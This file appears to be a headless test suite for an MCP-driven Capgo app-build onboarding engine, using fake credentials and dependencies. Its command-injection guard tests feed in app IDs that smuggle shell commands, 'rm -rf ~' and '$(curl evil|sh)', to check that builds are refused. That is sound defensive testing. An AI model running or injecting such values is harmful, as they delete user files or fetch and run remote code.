#!/usr/bin/env node
/** Headless tests for the MCP-conducted Capgo Builder onboarding engine. */
import process from 'node:process'
import { mkdirSync, mkdtempSync, realpathSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'

const MCP_TEST_APP_ROOT = realpathSync(mkdtempSync(join(tmpdir(), 'capgo-mcp-onboarding-')))
const MCP_FIXTURE_SA = join(MCP_TEST_APP_ROOT, 'creds', 'sa.json')
const MCP_FIXTURE_SA_BAD = join(MCP_TEST_APP_ROOT, 'creds', 'bad.json')
const MCP_FIXTURE_P8 = join(MCP_TEST_APP_ROOT, 'AuthKey.p8')
const MCP_FIXTURE_KEYSTORE = join(MCP_TEST_APP_ROOT, 'creds', 'x.p12')

function ensureMcpOnboardingFixtureFiles() {
  mkdirSync(join(MCP_TEST_APP_ROOT, 'creds'), { recursive: true })
  const saBody = JSON.stringify({
    type: 'service_account',
    client_email: 'sa@proj-1.iam.gserviceaccount.com',
    private_key: '-----BEGIN PRIVATE KEY-----\nK\n-----END PRIVATE KEY-----\n',
    project_id: 'proj-1',
    token_uri: 'https://oauth2.googleapis.com/token',
  })
  writeFileSync(MCP_FIXTURE_SA, saBody)
  writeFileSync(MCP_FIXTURE_SA_BAD, saBody)
  writeFileSync(MCP_FIXTURE_P8, '-----BEGIN PRIVATE KEY-----\nFAKE\n-----END PRIVATE KEY-----\n')
  writeFileSync(MCP_FIXTURE_KEYSTORE, Buffer.from([0x30, 0x82, 0x01, 0x00]))
}
ensureMcpOnboardingFixtureFiles()

console.log('🧪 Testing MCP Builder onboarding...\n')

const { renderResult, ONBOARDING_RULES } = await import('../src/build/onboarding/mcp/contract.ts')
const { readScopedMcpCredentialFile } = await import('../src/build/onboarding/mcp/scoped-credential-path.ts')
const { clearAllSessions } = await import('../src/build/onboarding/mcp/session-state.ts')

let pass = 0
let fail = 0
async function test(name, fn) {
  clearAllSessions() // isolate the process-local session platform between cases
  try { console.log(`\n🔍 ${name}`); await fn(); console.log(`✅ PASSED: ${name}`); pass++ }
  catch (e) { console.error(`❌ FAILED: ${name}`); console.error(`   ${e.message}`); fail++ }
}
function eq(a, b, msg) { if (a !== b) throw new Error(msg || `Expected ${JSON.stringify(b)}, got ${JSON.stringify(a)}`) }
function ok(c, msg) { if (!c) throw new Error(msg || 'expected truthy') }

const { decideStart, decideAdvance } = await import('../src/build/onboarding/mcp/engine.ts')

const facts = (o = {}) => ({
  capacitorProject: true,
  appId: 'com.acme.app',
  platformsDetected: ['ios', 'android'],
  authenticated: true,
  appRegistered: true,
  ...o,
})

// Build a minimal fake deps with no android-specific fields (for non-android tests)
function minimalFakeDeps(o = {}) {
  return {
    cwd: MCP_TEST_APP_ROOT,
    hasSavedKey: () => true,
    getAppId: async () => 'com.acme.app',
    detectPlatforms: async () => ['ios', 'android'],
    isAppRegistered: async () => true,
    loadProgress: async () => null,
    loadAndroidProgress: async () => null,
    androidEffectDeps: {
      generateKeystore: () => { throw new Error('not implemented') },
      listKeystoreAliases: () => { throw new Error('not implemented') },
      tryUnlockPrivateKey: () => { throw new Error('not implemented') },
      validateServiceAccountJson: async () => { throw new Error('not implemented') },
      updateSavedCredentials: async () => {},
      loadSavedCredentials: async () => null,
      saveAndroidProgress: async () => {},
      loadAndroidProgress: async () => null,
      deleteAndroidProgress: async () => {},
      readFile: async () => { throw new Error('not implemented') },
      copyFile: async () => {},
      runOAuthFlow: async () => { throw new Error('not implemented') },
      fetchUserInfo: async () => ({ email: 'u@x.com', sub: 'sub123' }),
      getAccessToken: async () => 'tok',
      revokeToken: async () => {},
      listProjects: async () => [],
      createProject: async () => { throw new Error('not implemented') },
      enableService: async () => {},
      ensureServiceAccount: async () => { throw new Error('not implemented') },
      createServiceAccountKey: async () => { throw new Error('not implemented') },
      inviteServiceAccount: async () => {},
      findAndroidApplicationIds: async () => [],
      startOAuthFlow: async () => ({ authUrl: 'https://auth', redirectUri: 'http://127.0.0.1/callback', result: new Promise(() => {}), close() {} }),
    },
    oauthSession: {
      begin: async () => ({ signInUrl: 'https://api.capgo.app/builder_auth_direct/google/start?s=X' }),
      poll: () => ({ status: 'absent' }),
      clear: () => {},
    },
    ...o,
  }
}

const { gatherFacts, runStart, runAdvance } = await import('../src/build/onboarding/mcp/engine.ts')

const fakeDeps = (o = {}) => ({
  cwd: MCP_TEST_APP_ROOT,
  hasSavedKey: () => true,
  getAppId: async () => 'com.acme.app',
  detectPlatforms: async () => ['ios'],
  isAppRegistered: async () => true,
  loadProgress: async () => null,
  loadAndroidProgress: async () => null,
  androidEffectDeps: minimalFakeDeps().androidEffectDeps,
  oauthSession: minimalFakeDeps().oauthSession,
  ...o,
})

const { registerOnboardingTools } = await import('../src/build/onboarding/mcp/onboarding-tools.ts')

function fakeServer() {
  const tools = {}
  return {
    tools,
    registerTool(name, _config, handler) { tools[name] = { handler } },
    registerPrompt() {},
  }
}

function appPhaseDeps(o = {}) {
  let registered = false
  return {
    cwd: MCP_TEST_APP_ROOT,
    hasSavedKey: () => true,
    getAppId: async () => 'com.acme.app',
    detectPlatforms: async () => ['ios', 'android'],
    isAppRegistered: async () => registered,
    loadProgress: async () => null,
    loadAndroidProgress: async () => null,
    registerApp: async () => { registered = true; return { ok: true } },
    androidEffectDeps: minimalFakeDeps().androidEffectDeps,
    oauthSession: minimalFakeDeps().oauthSession,
    ...o,
  }
}

// ─── Plan B: Android credentials (new OAuth-default bridge) ──────────────────
const { decideAndroid } = await import('../src/build/onboarding/mcp/engine.ts')

// ── androidBridgeDeps: build a full fake EngineDeps that drives the real core ──
//
// The fake uses in-memory progress state and canned responses so tests are
// isolated from the real file system, GCP APIs, and browser OAuth.

// Fake broker-backed session mirroring broker-session.ts (begin/poll/clear). begin() flips to pending and
// returns the sign-in URL; helpers flip to awaiting_code / done / error.
function makeOAuthSessionFake() {
  let _entry = null
  const signInUrl = 'https://api.capgo.app/builder_auth_direct/google/start?s=PUB'
  return {
    begin: async (_appId) => { _entry = { status: 'pending', signInUrl }; return { signInUrl } },
    poll: (_appId, _confirmCode) => {
      if (!_entry) return { status: 'absent' }
      return { status: _entry.status, signInUrl: _entry.signInUrl, accessToken: _entry.accessToken, expiresAt: _entry.expiresAt, error: _entry.error }
    },
    clear: (_appId) => { _entry = null },
    // test helpers: flip the fake session to a later broker status
    _setDone(tokens) { if (_entry) { _entry.status = 'done'; _entry.accessToken = tokens.accessToken; _entry.expiresAt = tokens.expiresAt } },
    _setAwaitingCode() { if (_entry) { _entry.status = 'awaiting_code' } },
    _setError(err) { if (_entry) { _entry.status = 'error'; _entry.error = err instanceof Error ? err.message : String(err) } },
  }
}

function androidBridgeDeps(overrides = {}) {
  // In-memory android progress store
  let _androidProgress = null
  const callOrder = []

  const oauthSession = makeOAuthSessionFake()

  // controllable fake PendingOAuthSession
  let _oauthResolve = null
  const fakeOAuthSession = {
    authUrl: 'https://accounts.google.com/o/oauth2/v2/auth?fake=1',
    redirectUri: 'http://127.0.0.1:12345/callback',
    result: new Promise((res) => { _oauthResolve = res }),
    close() {},
  }

  // D2: default terminal launch deps — non-macOS by default so existing tests pass
  const defaultCanLaunchTerminal = () => false
  const defaultLaunchBuildInTerminal = async () => ({ ok: false, error: 'not implemented' })

  const effectDeps = {
    // Keystore — not used in these tests but must be present
    generateKeystore: () => ({
      p12Base64: 'base64ks==',
      alias: 'release',
      notAfter: new Date(2030, 1, 1),
    }),
    listKeystoreAliases: () => ({ ok: true, aliases: ['release'] }),
    tryUnlockPrivateKey: () => ({ ok: true }),

    // SA validation — always passes
    validateServiceAccountJson: async () => ({
      ok: true,
      serviceAccountEmail: 'sa@proj-1.iam.gserviceaccount.com',
      projectId: 'proj-1',
    }),

    // Credentials persistence
    updateSavedCredentials: async (appId, platform, creds) => {
      callOrder.push('updateSavedCredentials')
      effectDeps._savedCreds = creds
    },
    loadSavedCredentials: async () => null,

    // Progress persistence (in-memory)
    saveAndroidProgress: async (appId, prog) => { _androidProgress = prog },
    loadAndroidProgress: async (appId) => _androidProgress,
    deleteAndroidProgress: async () => { _androidProgress = null },

    // File system (fake — returns placeholder bytes)
    readFile: async () => Buffer.from('{"type":"service_account","project_id":"proj-1"}'),
    copyFile: async () => {},

    // OAuth — unused in fire-and-poll path (bridge uses startAndroidOAuth instead)
    runOAuthFlow: async () => { throw new Error('runOAuthFlow must not be called in MCP bridge') },
    fetchUserInfo: async (accessToken) => ({ email: 'user@example.com', sub: 'google-sub-123' }),
    getAccessToken: async () => {
      callOrder.push('getAccessToken')
      return 'access-token-fake'
    },
    revokeToken: async () => { callOrder.push('revokeToken') },

    // GCP
    listProjects: async () => {
      callOrder.push('listProjects')
      return [{ projectId: 'proj-1', name: 'Proj 1', projectNumber: '111' }]
    },
    createProject: async () => { throw new Error('createProject not expected') },
    enableService: async () => { callOrder.push('enableService') },
    ensureServiceAccount: async () => {
      callOrder.push('ensureServiceAccount')
      return { account: { email: 'sa@proj-1.iam.gserviceaccount.com', uniqueId: 'uid-1' }, created: true }
    },
    createServiceAccountKey: async () => {
      callOrder.push('createServiceAccountKey')
      return { privateKeyDataBase64: 'sa-key-base64==' }
    },

    // Play API
    inviteServiceAccount: async () => { callOrder.push('inviteServiceAccount') },

    // Android package detection
    findAndroidApplicationIds: async () => {
      callOrder.push('findAndroidApplicationIds')
      return ['com.acme.app']
    },

    // Non-blocking OAuth (fire-and-poll)
    startOAuthFlow: async () => fakeOAuthSession,

    // Callbacks
    onStatus: undefined,
    onLog: undefined,
  }

  const deps = {
    cwd: MCP_TEST_APP_ROOT,
    hasSavedKey: () => true,
    getAppId: async () => 'com.acme.app',
    detectPlatforms: async () => ['android'],
    isAppRegistered: async () => true,
    loadProgress: async () => null,
    loadAndroidProgress: async () => _androidProgress,
    registerApp: async () => ({ ok: true }),
    setAndroidServiceAccountPath: async () => {},
    readBuildRecord: async () => null,
    buildRecordPath: (appId, platform) => `/tmp/capgo-build-record-${appId}-${platform}.json`,
    setIosApiKey: async () => {},
    finalizeIosCredentials: async () => ({ ok: true }),
    androidEffectDeps: effectDeps,
    oauthSession: oauthSession,
    // D2: terminal launch deps (default: non-macOS, so existing tests pass unchanged)
    canLaunchTerminal: defaultCanLaunchTerminal,
    launchBuildInTerminal: defaultLaunchBuildInTerminal,
    // expose internal helpers for tests
    _callOrder: callOrder,
    _savedCreds: () => effectDeps._savedCreds,
    _oauthFakeSession: fakeOAuthSession,
    _oauthResolve: () => _oauthResolve,
    _oauthSession: oauthSession,
    _setAndroidProgress: (p) => { _androidProgress = p },
    _getAndroidProgress: () => _androidProgress,
    ...overrides,
  }

  return deps
}

// ─── Plan 4: iOS credentials (granular shared-engine path, S6a) ──────────────
// The coarse decideIos/ios-finalize path is GONE: decideIos now drives the
// shared iOS flow engine (ios/flow.ts) step by step — verifying-key →
// verify-app → creating-certificate → creating-profile → saving-credentials →
// ask-build — with carried transients in the per-app session registry. The
// deep per-step assertions live in test-mcp-ios-flow.mjs; this block pins the
// driver-level contract the rest of this suite builds on.
const { decideIos } = await import('../src/build/onboarding/mcp/engine.ts')
const { clearAllSessions: clearIosSessions } = await import('../src/build/onboarding/mcp/session-state.ts')

// Fake iOS world: an in-memory progress store + canned IosEffectDeps that walk
// the granular create-new chain without fs or network. verify-app passes
// through via its fetch-failed branch by default (no listApps wired) — the
// parked verify-app gate behavior is covered in test-mcp-ios-flow.mjs.
function iosDeps(o = {}) {
  const { iosEffectDeps: iosOverrides, ...rest } = o
  let prog = null
  const iosEffectDeps = {
    verifyApiKey: async () => ({ teamId: 'T' }),
    generateCsr: () => ({ csr: 'CSR_PEM', privateKeyPem: 'PRIV_PEM' }),
    createCertificate: async () => ({ certificateId: 'C', certificateContent: 'CERT_DER', expirationDate: 'x', teamId: 'T' }),
    createP12: () => 'p12',
    createProfile: async () => ({ profileId: 'P', profileName: 'Capgo', profileBase64: 'prof' }),
    readFile: async () => Buffer.from('-----BEGIN PRIVATE KEY-----\nFAKE\n-----END PRIVATE KEY-----'),
    copyFile: async () => {},
    isMacOS: () => true,
    openExternal: () => {},
    loadProgress: async () => prog,
    saveProgress: async (_appId, p) => { prog = p },
    deleteProgress: async () => { prog = null },
    updateSavedCredentials: async () => {},
    loadSavedCredentials: async () => null,
    ...(iosOverrides || {}),
  }
  return {
    cwd: MCP_TEST_APP_ROOT,
    hasSavedKey: () => true,
    getAppId: async () => 'com.acme.app',
    detectPlatforms: async () => ['ios'],
    isAppRegistered: async () => true,
    loadProgress: async () => prog,
    loadAndroidProgress: async () => null,
    registerApp: async () => ({ ok: true }),
    readBuildRecord: async () => null,
    buildRecordPath: (appId, platform) => `/tmp/capgo-build-record-${appId}-${platform}.json`,
    iosEffectDeps,
    androidEffectDeps: minimalFakeDeps().androidEffectDeps,
    oauthSession: minimalFakeDeps().oauthSession,
    // D2: default non-macOS so existing tests pass unchanged
    canLaunchTerminal: () => false,
    launchBuildInTerminal: async () => ({ ok: false, error: 'not implemented' }),
    _setIosProgress: (p) => { prog = p },
    _getIosProgress: () => prog,
    ...rest,
  }
}

const iosFacts = (o = {}) => ({
  capacitorProject: true,
  appId: 'com.acme.app',
  platformsDetected: ['ios'],
  authenticated: true,
  appRegistered: true,
  androidProgress: null,
  iosProgress: null,
  ...o,
})

/** Minimal valid iOS progress skeleton for direct decideIos calls. */
function iosProgressFixture(o = {}) {
  const { completedSteps = {}, ...rest } = o
  return {
    platform: 'ios',
    appId: 'com.acme.app',
    startedAt: '2026-01-01T00:00:00.000Z',
    setupMethod: 'create-new',
    ...rest,
    completedSteps,
  }
}

// ─── Task C2: build hand-off + checkBuild confirm ────────────────────────────

// Helper: progress at build-ready (all android credential steps done)
function buildReadyProgress() {
  return {
    platform: 'android',
    appId: 'com.acme.app',
    startedAt: new Date().toISOString(),
    serviceAccountForkSeen: true,
    serviceAccountMethod: 'generate',
    keystoreMethod: 'generate',
    keystoreAlias: 'release',
    keystoreStorePassword: 'storePw',
    keystoreKeyPassword: 'keyPw',
    _keystoreBase64: 'base64ks==',
    _serviceAccountKeyBase64: 'sakeybase64==',
    completedSteps: {
      keystoreReady: { keystorePath: 'android/app/release.p12', alias: 'release', isGenerated: true },
      googleSignInComplete: { email: 'user@example.com', googleSubject: 'sub123', scope: 'openid' },
      playAccountChosen: { developerId: '1234567890123456789' },
      gcpProjectChosen: { projectId: 'proj-1', displayName: 'Proj 1', createdByOnboarding: false },
      androidPackageChosen: { packageName: 'com.acme.app', source: 'gradle' },
      serviceAccountProvisioned: { email: 'sa@proj-1.iam.gserviceaccount.com', projectId: 'proj-1' },
      playInviteProvisioned: { developerId: '1234567890123456789', serviceAccountEmail: 'sa@proj-1.iam.gserviceaccount.com' },
    },
  }
}

// ─── Command-injection guard: unsafe appId ───────────────────────────────────

await test('runBuild: evil appId → kind:error, state:build-appid-unsafe, launchBuildInTerminal NOT called', async () => {
  let launchCalled = false
  const deps = androidBridgeDeps({
    // Override getAppId to return a malicious value
    getAppId: async () => 'com.evil; rm -rf ~',
    buildRecordPath: (appId, platform) => `/tmp/capgo-build-record-${appId}-${platform}.json`,
    readBuildRecord: async () => null,
    canLaunchTerminal: () => true,
    launchBuildInTerminal: async () => { launchCalled = true; return { ok: true } },
  })
  deps._setAndroidProgress(buildReadyProgress())
  const r = await runAdvance(deps, { runBuild: true, platform: 'android' })
  eq(r.kind, 'error', `expected kind:error, got ${r.kind}`)
  eq(r.state, 'build-appid-unsafe', `expected state:build-appid-unsafe, got ${r.state}`)
  eq(r.phase, 'build', `expected phase:build, got ${r.phase}`)
  ok(r.summary && r.summary.includes("isn't a valid package name"), `summary must mention invalid package name, got: ${r.summary}`)
  ok(r.summary.includes('capacitor config'), `summary must mention "capacitor config", got: ${r.summary}`)
  eq(launchCalled, false, 'launchBuildInTerminal must NOT be called for unsafe appId')
  ok(!('command' in (r.context ?? {})), 'result must not contain context.command for unsafe appId')
})

await test('runBuild: evil appId $(injection) → kind:error, state:build-appid-unsafe', async () => {
  const deps = androidBridgeDeps({
    getAppId: async () => 'com.evil$(curl evil|sh)',
    buildRecordPath: (appId, platform) => `/tmp/capgo-build-record-${appId}-${platform}.json`,
    readBuildRecord: async () => null,
    canLaunchTerminal: () => false,
    launchBuildInTerminal: async () => ({ ok: false, error: 'not called' }),
  })
  deps._setAndroidProgress(buildReadyProgress())
  const r = await runAdvance(deps, { runBuild: true, platform: 'android' })
  eq(r.kind, 'error')
  eq(r.state, 'build-appid-unsafe')
})

await test('checkBuild: evil appId → kind:error, state:build-appid-unsafe', async () => {
  const deps = androidBridgeDeps({
    getAppId: async () => 'com.evil; rm -rf ~',
    buildRecordPath: (appId, platform) => `/tmp/capgo-build-record-${appId}-${platform}.json`,
    readBuildRecord: async () => ({
      schemaVersion: 1,
      jobId: 'j1',
      appId: 'com.evil; rm -rf ~',
      platform: 'android',
      buildMode: 'release',
      status: 'success',
      outputUrl: 'https://capgo.app/d/abc',
      qrCodeAscii: null,
      qrCodePngPath: null,
      finishedAt: new Date().toISOString(),
    }),
  })
  deps._setAndroidProgress(buildReadyProgress())
  const r = await runAdvance(deps, { checkBuild: true, platform: 'android' })
  eq(r.kind, 'error', `expected kind:error for checkBuild with evil appId, got ${r.kind}`)
  eq(r.state, 'build-appid-unsafe', `expected state:build-appid-unsafe, got ${r.state}`)
})

await test('runBuild: valid appId com.acme.app passes the unsafe guard → use-start-tool corrective', async () => {
  const deps = androidBridgeDeps({
    getAppId: async () => 'com.acme.app',
  })
  deps._setAndroidProgress(savedBuildReadyProgress()) // contract: runBuild now requires the credentials-saved marker
  const r = await runAdvance(deps, { runBuild: true, platform: 'android' })
  ok(r.state !== 'build-appid-unsafe', 'valid appId must not trigger the unsafe guard')
  eq(r.state, 'build-use-start-tool', `expected build-use-start-tool, got ${r.state}`)
  eq(r.next.tool, 'start_capgo_build', 'corrective must point at start_capgo_build')
})

// ─── Task A2: mapAndroidView — keystore step mappings ────────────────────────

const { mapAndroidView } = await import('../src/build/onboarding/mcp/engine.ts')
const { androidViewForStep } = await import('../src/build/onboarding/android/flow.ts')

const minimalProgress = {
  platform: 'android',
  appId: 'com.x',
  startedAt: new Date().toISOString(),
  completedSteps: {},
}
const minimalFacts = {
  capacitorProject: true,
  appId: 'com.x',
  platformsDetected: ['android'],
  authenticated: true,
  appRegistered: true,
  androidProgress: minimalProgress,
  iosProgress: null,
}

// ─── Task A3: persistAndroidInput — keystore inputs ──────────────────────────

// Helper: build in-memory androidEffectDeps for keystore persist tests
function makeKeystorePersistDeps(initialProgress = null) {
  let _progress = initialProgress
  const effectDeps = {
    ...minimalFakeDeps().androidEffectDeps,
    saveAndroidProgress: async (_appId, prog) => { _progress = prog },
    loadAndroidProgress: async (_appId) => _progress,
    deleteAndroidProgress: async () => { _progress = null },
    readFile: async () => Buffer.from('{"type":"service_account"}'),
    readMcpKeystore: (path) => readScopedMcpCredentialFile(path, 'keystore', MCP_TEST_APP_ROOT),
  }
  const deps = {
    ...minimalFakeDeps(),
    getAppId: async () => 'com.test.app',
    // Same store as effectDeps — production reads one progress file for both;
    // a null top-level read made the fail-closed gate see 'welcome' (fixture bug).
    loadAndroidProgress: async () => _progress,
    androidEffectDeps: effectDeps,
    _getProgress: () => _progress,
    _setProgress: (p) => { _progress = p },
  }
  return deps
}

// ─── Task A4: Remove short-circuit + real keystore engine tests ──────────────
//
// These tests use REAL keystore primitives (node-forge) wired into androidEffectDeps
// and a fake writeKeystoreFile that records what was written.
// They prove the MCP bridge drives the interactive keystore flow end-to-end.

import { writeFile, readFile as fsReadFile, mkdir } from 'node:fs/promises'
import { join as pathJoin } from 'node:path'
import { generateKeystore as realGenerateKeystore, listKeystoreAliases as realListKeystoreAliases, tryUnlockPrivateKey as realTryUnlockPrivateKey, generateRandomPassword as realGenerateRandomPassword } from '../src/build/onboarding/android/keystore.ts'

// Build fake deps that use REAL keystore primitives but fake everything else
function makeRealKeystoreDeps(overrides = {}) {
  let _androidProgress = null
  let _writtenKeystorePath = null
  let _writtenKeystoreBase64 = null

  const tmpDir = pathJoin(tmpdir(), `mcp-keystore-test-${Date.now()}-${Math.random().toString(36).slice(2)}`)

  const effectDeps = {
    // REAL keystore primitives
    generateKeystore: realGenerateKeystore,
    listKeystoreAliases: realListKeystoreAliases,
    tryUnlockPrivateKey: realTryUnlockPrivateKey,

    validateServiceAccountJson: async () => ({
      ok: true,
      serviceAccountEmail: 'sa@proj-1.iam.gserviceaccount.com',
      projectId: 'proj-1',
    }),

    updateSavedCredentials: async () => {},
    loadSavedCredentials: async () => null,

    saveAndroidProgress: async (_appId, prog) => { _androidProgress = prog },
    loadAndroidProgress: async (_appId) => _androidProgress,
    deleteAndroidProgress: async () => { _androidProgress = null },

    // Real file reads (for when effect needs to read the generated .p12)
    readFile: async (path) => {
      return fsReadFile(path)
    },
    readMcpKeystore: (path) => readScopedMcpCredentialFile(path, 'keystore', tmpDir),
    copyFile: async () => {},

    runOAuthFlow: async () => { throw new Error('runOAuthFlow must not be called') },
    fetchUserInfo: async () => ({ email: 'u@x.com', sub: 'sub123' }),
    getAccessToken: async () => 'tok',
    revokeToken: async () => {},
    listProjects: async () => [],
    createProject: async () => { throw new Error('createProject not expected') },
    enableService: async () => {},
    ensureServiceAccount: async () => { throw new Error('ensureServiceAccount not expected') },
    createServiceAccountKey: async () => { throw new Error('createServiceAccountKey not expected') },
    inviteServiceAccount: async () => {},
    findAndroidApplicationIds: async () => ['com.x'],
    startOAuthFlow: async () => ({ authUrl: 'https://auth', redirectUri: 'http://127.0.0.1/callback', result: new Promise(() => {}), close() {} }),
  }

  // writeKeystoreFile: writes to a tmp dir, records path + base64
  const writeKeystoreFile = async (appId, base64, alias) => {
    await mkdir(tmpDir, { recursive: true })
    const filePath = pathJoin(tmpDir, `${alias}.p12`)
    const bytes = Buffer.from(base64, 'base64')
    await writeFile(filePath, bytes)
    _writtenKeystorePath = filePath
    _writtenKeystoreBase64 = base64
    return filePath
  }

  const deps = {
    cwd: tmpDir,
    hasSavedKey: () => true,
    getAppId: async () => 'com.x',
    detectPlatforms: async () => ['android'],
    isAppRegistered: async () => true,
    loadProgress: async () => null,
    loadAndroidProgress: async () => _androidProgress,
    registerApp: async () => ({ ok: true }),
    setAndroidServiceAccountPath: async () => {},
    readBuildRecord: async () => null,
    buildRecordPath: (appId, platform) => pathJoin(tmpDir, `build-record-${appId}-${platform}.json`),
    setIosApiKey: async () => {},
    finalizeIosCredentials: async () => ({ ok: true }),
    androidEffectDeps: effectDeps,
    oauthSession: {
      begin: async () => ({ signInUrl: 'https://api.capgo.app/builder_auth_direct/google/start?s=X' }),
      poll: () => ({ status: 'absent' }),
      clear: () => {},
    },
    canLaunchTerminal: () => false,
    launchBuildInTerminal: async () => ({ ok: false, error: 'not implemented' }),
    writeKeystoreFile,
    _getAndroidProgress: () => _androidProgress,
    _setAndroidProgress: (p) => { _androidProgress = p },
    _getWrittenKeystorePath: () => _writtenKeystorePath,
    _getWrittenKeystoreBase64: () => _writtenKeystoreBase64,
    _tmpDir: tmpDir,
    ...overrides,
  }
  return deps
}

// ─── Hostile-review fixes (2026-06-12) ────────────────────────────────────────
// Build-phase preconditions + stale-record correlation, the __manual__ package
// sentinel, the invalid-playDeveloperId corrective, OAuth error containment,
// the fail-closed android input gate, and production-deps hardening.

// Progress carrying the post-save marker the real tail save writes
// (completedSteps.credentialsSaved) — the state decideBuildPhase actually
// renders from in the live flow. buildReadyProgress() (above) deliberately
// lacks it, modeling a flow that never reached the save.
function savedBuildReadyProgress() {
  const p = buildReadyProgress()
  return { ...p, completedSteps: { ...p.completedSteps, credentialsSaved: { savedAt: new Date().toISOString() } } }
}

// Helper: progress parked at google-sign-in (keystore done, generate method chosen,
// sign-in not complete).
function signInParkedProgress() {
  const p = buildReadyProgress()
  delete p.completedSteps.googleSignInComplete
  delete p.completedSteps.playAccountChosen
  delete p.completedSteps.gcpProjectChosen
  delete p.completedSteps.androidPackageChosen
  delete p.completedSteps.serviceAccountProvisioned
  delete p.completedSteps.playInviteProvisioned
  return p
}

await test('hostile: writeKeystoreFile writes the .p12 with owner-only permissions (0600)', async () => {
  const { buildDeps } = await import('../src/build/onboarding/mcp/onboarding-tools.ts')
  const { mkdtemp, stat, rm } = await import('node:fs/promises')
  const dir = await mkdtemp(pathJoin(tmpdir(), 'capgo-p12-mode-'))
  const prevCwd = process.cwd()
  process.chdir(dir) // buildDeps captures cwd at construction
  try {
    const deps = buildDeps({})
    const p = await deps.writeKeystoreFile('com.acme.app', Buffer.from('p12-bytes').toString('base64'), 'release')
    const st = await stat(p)
    eq(st.mode & 0o777, 0o600, `expected 0600 on the .p12, got 0${(st.mode & 0o777).toString(8)}`)
  }
  finally {
    process.chdir(prevCwd)
    await rm(dir, { recursive: true, force: true })
  }
})
console.log(`\n📊 Results: ${pass} passed, ${fail} failed`)
if (fail > 0)
  process.exit(1)
